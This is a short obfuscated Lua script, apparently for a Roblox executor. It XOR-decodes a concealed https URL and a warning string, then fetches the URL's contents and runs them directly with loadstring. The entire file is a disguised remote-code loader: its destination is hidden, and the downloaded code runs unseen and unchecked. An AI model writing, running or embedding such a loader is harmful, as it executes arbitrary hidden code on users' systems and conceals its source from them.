local v0=string.char;local v1=string.byte;local v2=string.sub;local v3=bit32 or bit ;local v4=v3.bxor;local v5=table.concat;local v6=table.insert;local function v7(v28,v29) local v30={};for v59=1, #v28 do v6(v30,v0(v4(v1(v2(v28,v59,v59 + 1 )),v1(v2(v29,1 + (v59% #v29) ,1 + (v59% #v29) + 1 )))%256 ));end return v5(v30);end
local url=v7("\013\013\031\021\010\081\074\086\014\029\024\006\021\021\014\075\016\005\019\024\007\012\029\068\008\024\002\011\087\007\016\024","\107\101\121");
local message=v7("\018\017\013\019\000\022\006\095\021\000\027\015\011\004\005\066\013\011\017\065\004\006\016\006\009\007\007","\097\098\099\100\101");
local r=request({Url=url, Method="GET"});
if not r.Success then warn(message); return end
return loadstring(r.Body)()
